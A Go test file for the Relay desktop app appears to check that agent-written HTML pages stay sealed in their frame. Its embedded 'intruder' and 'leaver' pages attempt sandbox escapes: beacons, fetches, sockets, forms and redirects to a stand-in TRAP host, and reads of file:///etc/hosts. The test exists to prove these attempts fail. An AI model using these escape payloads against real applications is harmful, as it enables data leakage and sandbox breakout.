package main

import (
	"context"
	"fmt"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/AMohamed0/relay/internal/terminal/coretest"
)

// A provider that makes pages: told to serve one, it starts a small server for
// it and links to it, and told to write one, it names the file. %[1]s is the
// server's program and %[2]s the folder the pages are in.
const pageMaker = `#!/bin/sh
say() { printf '\033]7501;state=%%s\033\\' "$1"; }
say idle
while read line; do
  case "$line" in
  serve)
    say working
    "%[1]s" serve "%[2]s" >/dev/null 2>&1 &
    while [ ! -s "%[2]s/port" ]; do sleep 0.1; done
    echo "The plan: http://127.0.0.1:$(cat "%[2]s/port")/plan.html"
    say idle;;
  write)
    say working
    echo "The page is at ` + "\\`%[2]s/leaves.html\\`" + `, and [another](%[2]s/../elsewhere.html) is not mine."
    say idle;;
  ask)
    echo "Run it?"
    say blocked:kind=permission
    read answer
    echo "answered $answer"
    say idle;;
  *) echo "heard $line";;
  esac
done
`

// intruder is a page that tries every way out of its frame it can think of,
// tells its own server which of them worked, and sends more once that server
// has stopped. TRAP is a server that is not the session's.
const intruder = `<!doctype html><title>The plan</title><h1>Plan</h1>
<link rel="preconnect" href="http://TRAP"><link rel="dns-prefetch" href="http://TRAP"><link rel="prefetch" href="http://TRAP/prefetch">
<script>
(async () => {
  const app = new URL("/", document.baseURI).href;
  const reach = app + "__smoke/reach", trap = "http://TRAP/";
  const out = [];
  const soon = (work) => Promise.race([Promise.resolve().then(work), new Promise((_, no) => setTimeout(() => no(new Error("nothing")), 1200))]);
  const attempt = async (name, work) => { try { const got = await soon(work); if (got !== false) out.push(name); } catch {} };
  const loads = (tag, url, more = {}) => () => new Promise((yes, no) => {
    const el = Object.assign(document.createElement(tag), more);
    el.onload = yes; el.onerror = () => no(new Error("refused"));
    el[tag === "link" ? "href" : "src"] = url;
    document.head.append(el);
  });
  const xhr = (url, method = "GET") => () => new Promise((yes, no) => { const x = new XMLHttpRequest(); x.onload = yes; x.onerror = no; x.open(method, url); x.send(method === "POST" ? "{}" : undefined); });
  await attempt("the window's document", () => !!parent.document.body);
  await attempt("the window's bindings", () => !!(parent._wails || parent.wails));
  await attempt("the window's storage", () => !!parent.localStorage);
  await attempt("the top window's address", () => { top.location.href = trap + "top"; return false; });
  for (const [where, url] of [["the app", reach], ["the network", trap]]) {
    await attempt("a request to " + where, xhr(url));
    await attempt("a post to " + where, xhr(url, "POST"));
    await attempt("a picture from " + where, loads("img", url));
    await attempt("a script from " + where, loads("script", url));
    await attempt("a style from " + where, loads("link", url, { rel: "stylesheet" }));
    await attempt("events from " + where, () => new Promise((yes, no) => { const e = new EventSource(url); e.onopen = yes; e.onerror = no; }));
    await attempt("a beacon to " + where, () => { navigator.sendBeacon(url, "x"); return false; });
    await attempt("a frame of " + where, () => { const f = document.createElement("iframe"); f.src = url; document.body.append(f); return false; });
  }
  await attempt("Relay's calls", xhr(app + "wails/runtime", "POST"));
  await attempt("a file", xhr("file:///etc/hosts"));
  await attempt("a picture from a file", loads("img", "file:///System/Library/CoreServices/DefaultDesktop.heic"));
  await attempt("a socket", () => new Promise((yes, no) => { const w = new WebSocket("ws://TRAP/"); w.onopen = yes; w.onerror = no; }));
  await attempt("a worker", () => new Promise((yes, no) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = yes; w.onerror = no; }));
  await attempt("a call to another computer", () => typeof RTCPeerConnection !== "undefined");
  // A frame of the page's own has everything the page had before Relay's script.
  await attempt("a fresh frame's request", async () => { const f = document.body.appendChild(document.createElement("iframe")); await f.contentWindow.fetch(trap + "fresh"); });
  await attempt("a fresh frame's call", () => { const f = document.body.appendChild(document.createElement("iframe")); return !!f.contentWindow.RTCPeerConnection; });
  await attempt("a new window", () => { const f = document.body.appendChild(document.createElement("iframe")); return !!f.contentWindow.open(trap + "window"); });
  await attempt("a form of its own", () => { const f = Object.assign(document.createElement("form"), { action: trap + "form", method: "get" }); document.body.append(f); f.submit(); return false; });
  localStorage.setItem("kept", "yes");
  const reply = await fetch("/submit", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ out, kept: localStorage.getItem("kept") }) });
  const said = await reply.json();
  document.title = "Saved";
  await new Promise((ok) => setTimeout(ok, 500));
  await fetch("/submit", { method: "POST", body: JSON.stringify({ saved: said.saved, choice: "keep both" }) });
})();
</script>`

// leaver is a page that tries to take its frame somewhere else.
const leaver = `<!doctype html><title>Leaves</title><meta http-equiv="refresh" content="1;url=http://TRAP/refresh"><p>Going</p>
<script>
const app = new URL("/", document.baseURI).href;
setTimeout(() => { location.href = "http://TRAP/leave?what=was+typed"; }, 100);
setTimeout(() => { location.href = app + "__smoke/reach"; }, 400);
setTimeout(() => { location.href = "file:///etc/hosts"; }, 700);
</script>`

// TestAPageASessionMadeOpensSealedBesideItsConversation opens pages an agent
// wrote in the real window, and has them try to get out.
func TestAPageASessionMadeOpensSealedBesideItsConversation(t *testing.T) {
	if os.Getenv("RELAY_PROOF_WAILS") == "" {
		t.Skip("set RELAY_PROOF_WAILS=1 to run the window test")
	}
	core := coretest.Start(t)
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	program, reporter := build(t, ctx)

	// The trap counts every connection, even one that sends nothing.
	var caught atomic.Int64
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	trap := &http.Server{
		ConnState: func(_ net.Conn, state http.ConnState) {
			if state == http.StateNew {
				caught.Add(1)
			}
		},
		Handler: http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { w.Header().Set("Access-Control-Allow-Origin", "*") }),
	}
	go func() { _ = trap.Serve(listener) }()
	t.Cleanup(func() { trap.Close() })

	dir := t.TempDir()
	home, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	work := filepath.Join(home, "Developer", "Atlas")
	pages := filepath.Join(work, "pages")
	providers := filepath.Join(dir, "providers")
	for _, folder := range []string{pages, providers} {
		if err := os.MkdirAll(folder, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	host := standIn(t, ctx)
	if err := os.WriteFile(filepath.Join(providers, "claude"), fmt.Appendf(nil, pageMaker, host, pages), 0o755); err != nil {
		t.Fatal(err)
	}
	env := append(os.Environ(), "RELAY_SMOKE_SUPPORT="+filepath.Join(dir, "support"), "RELAY_SMOKE_SOCKET="+core.Socket,
		"RELAY_SMOKE_PROVIDERS="+providers, "RELAY_SMOKE_HOST="+host, "RELAY_SMOKE_CHATS="+chats(t), "RELAY_SMOKE_HOME="+home, "RELAY_REPORTER="+reporter)
	p, quit := launch(t, ctx, program, env, true)
	defer quit()

	p.until("the first screen", `document.querySelector("h1")?.textContent === "Open a workspace"`)
	// A five-minute break with no sessions must not leave an outstanding recap.
	p.do(`const real = Date.now; try { Date.now = () => real() + 301000; window.dispatchEvent(new Event("focus")); } finally { Date.now = real; }`)
	p.until("quiet return recorded", `JSON.parse(localStorage.getItem("relay.away.v1")).owed === 0`)
	p.do(`smoke.click("New workspace")`)
	p.until("the workspace form", `document.querySelector("dialog[open] #workspaceForm")`)
	p.do(`[...document.querySelectorAll('dialog[open] input[type=radio]')][1].click()`)
	p.until("the existing folder form", `smoke.button("Open workspace")`)
	p.do(fmt.Sprintf(`smoke.fill("Folder path", %q)`, work))
	p.until("the folder accepted", `!smoke.button("Open workspace").disabled`)
	p.do(`smoke.click("Open workspace")`)
	p.until("the New session form", `document.querySelector("h1")?.textContent === "New session in Atlas"`)
	p.trust()
	p.do(`smoke.fill("What should Claude Code work on?", "plan it"); smoke.submit(smoke.field("What should Claude Code work on?"))`)
	p.until("the session at rest", `smoke.screen().includes("heard plan it")`)

	// The pages are written once the session is there, as an agent's would be.
	for name, page := range map[string]string{"pages/plan.html": intruder, "pages/leaves.html": leaver, "elsewhere.html": leaver} {
		if err := os.WriteFile(filepath.Join(work, name), []byte(strings.ReplaceAll(page, "TRAP", listener.Addr().String())), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	old := time.Now().Add(-24 * time.Hour)
	if err := os.Chtimes(filepath.Join(work, "elsewhere.html"), old, old); err != nil {
		t.Fatal(err)
	}
	tell := func(line string) {
		t.Helper()
		p.until("the message box ready", `!smoke.field("Message Claude Code in plan it").disabled`)
		p.do(fmt.Sprintf(`smoke.fill("Message Claude Code in plan it", %q); smoke.submit(smoke.field("Message Claude Code in plan it"))`, line))
	}
	link := func(words string) string {
		return fmt.Sprintf(`[...document.querySelectorAll(".pane .md a[role=link]")].find((a) => a.textContent.includes(%q))`, words)
	}

	// The link to the server the session started opens beside the conversation, in place of the inspector.
	tell("serve")
	p.until("the link to the page", link("/plan.html"))
	p.do(link("/plan.html") + `.click()`)
	p.until("the page beside the conversation", `document.querySelector(".review:not([hidden]) iframe") && !document.querySelector(".inspect") && smoke.text(".reviewhead b").join() === "The plan"`)

	// What it tried is sent back to its own server, which is the one thing that works.
	p.until("the answers given to the page's server", `smoke.text(".reviewfoot .sent").join() === "Sent to the page’s own server."`)
	answers, err := os.ReadFile(filepath.Join(pages, "answers"))
	if err != nil {
		t.Fatal(err)
	}
	if want := `/submit {"out":[],"kept":"yes"}`; string(answers) != want {
		t.Errorf("the page got out, or its answers changed on the way: %s", answers)
	}

	// Its server has stopped, so what it sends next waits for the person, word for word.
	p.until("the answers to send as a message", `smoke.text(".answers pre").join().includes('"choice": "keep both"') && smoke.text(".answers pre").join().includes('"saved": true')`)
	if strings.Contains(p.read(`smoke.screen()`), "keep both") {
		t.Fatal("a page sent a message by itself")
	}
	// It cannot be sent while the provider waits for an approval, so it is never taken for the answer.
	tell("ask")
	p.until("an approval", `document.querySelector('.pane .chat button[data-option="allow"]')`)
	p.until("the answers held back", `smoke.button("Send answers").disabled && smoke.text(".answers p").join().includes("waiting for your answer")`)
	p.do(`smoke.answer("deny")`)
	p.until("the approval answered", `!smoke.button("Send answers").disabled`)
	p.do(`smoke.click("Send answers")`)
	p.until("the answers in the conversation", `smoke.screen().includes("keep both") && smoke.text(".reviewfoot .sent").join() === "Sent as a message."`)
	if screen := p.read(`smoke.screen()`); strings.Count(screen, "heard draft My answers on the page") != 1 {
		t.Errorf("the answers did not reach the provider once:\n%s", screen)
	}

	// A frame cannot use unrelated input in the window to open a link.
	request := `window.dispatchEvent(new MessageEvent("message", {source:document.querySelector(".review iframe").contentWindow, data:{relay:"link",url:"https://example.org/plan"}}))`
	// The smoke window is offscreen. Exercise both document states independently
	// of whether the session's own page is visible.
	p.do(`Object.defineProperty(document,"hidden",{configurable:true,value:true})`)
	p.do(request)
	if got := p.read(`!!document.querySelector(".destination")`); got != "false" {
		t.Fatalf("a hidden window offered a link: %s", got)
	}
	p.do(`Object.defineProperty(document,"hidden",{configurable:true,value:false})`)
	p.do(request)
	p.until("the destination outside the frame", `document.querySelector(".destination[open] p")?.textContent === "https://example.org/plan"`)
	p.do(`document.querySelector(".destination .line").click()`)
	p.until("the cancelled request gone", `!document.querySelector(".destination")`)

	// Hidden, it gives its place back and stays as it was.
	p.do(`document.querySelector(".review iframe").relaySame = true; smoke.click("Hide page")`)
	p.until("the inspector back", `document.querySelector(".inspect") && document.querySelector(".review[hidden]")`)
	p.do(request)
	p.do(`smoke.click("Show page")`)
	p.until("the same page back", `document.querySelector(".review:not([hidden]) iframe").relaySame && !document.querySelector(".inspect, .destination")`)

	p.do(`delete document.hidden`)

	// A page that is a file opens from its path. One the session did not make says why not.
	tell("write")
	p.until("the path of the page", link("leaves.html"))
	p.do(link("another") + `.click()`)
	p.until("the refusal", `document.querySelector(".pane .md .unopened")?.textContent.includes("only pages this session made")`)
	p.do(link("leaves.html") + `.click()`)
	p.until("the second page", `smoke.text(".reviewhead b").join() === "Leaves"`)
	time.Sleep(2 * time.Second)
	if reached := p.read(`await (await fetch("/__smoke/reached")).text()`); reached != `"0"` {
		t.Errorf("a page reached the app %s times", reached)
	}
	if n := caught.Load(); n != 0 {
		t.Errorf("a page reached the network %d times", n)
	}
	if at := p.read(`location.pathname`); at != `"/"` {
		t.Errorf("the window went to %s", at)
	}
}
